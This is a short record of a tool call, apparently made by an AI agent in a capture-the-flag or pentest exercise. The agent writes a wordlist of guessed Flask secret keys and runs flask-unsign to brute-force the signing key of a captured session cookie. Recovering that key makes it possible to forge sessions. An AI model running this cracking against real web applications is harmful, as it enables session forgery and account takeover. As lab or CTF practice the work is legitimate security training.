# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"自建 SECRET_KEY 字典并用 flask-unsign 爆破 session","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1,2","command":"export PATH=$PATH:/home/djx/.local/bin\ncat \u003e /tmp/wl.txt \u003c\u003c'EOF'\nsecret\nsecretkey\nsecret_key\nsupersecret\nsuper-secret\nflask\nflasksecret\nchangeme\npassword\nadmin\ntest\ndebug\ndevdevelopmentkey\ndev\n Development Key\n you-will-never-guess\nthis-is-a-secret\nSECRET_KEY\ntradingplatform\ntrading\nTradingPlatform\njohn\njohndoe\nJohnDoe\n10032\nflag\nEOF\ncat /tmp/wl.txt | wc -l\ntimeout 120 flask-unsign --unsign --cookie 'session=eyJ1c2VyX2lkIjoxMDAzMn0.aw1k4A.shJMgwm9HN1GNJ4G5UbiMarzpF0' --wordlist /tmp/wl.txt 2\u003e\u00261 | grep -v Warning | tail -6","timeout":140},"identifier":"unsign_custom_wordlist"}
```

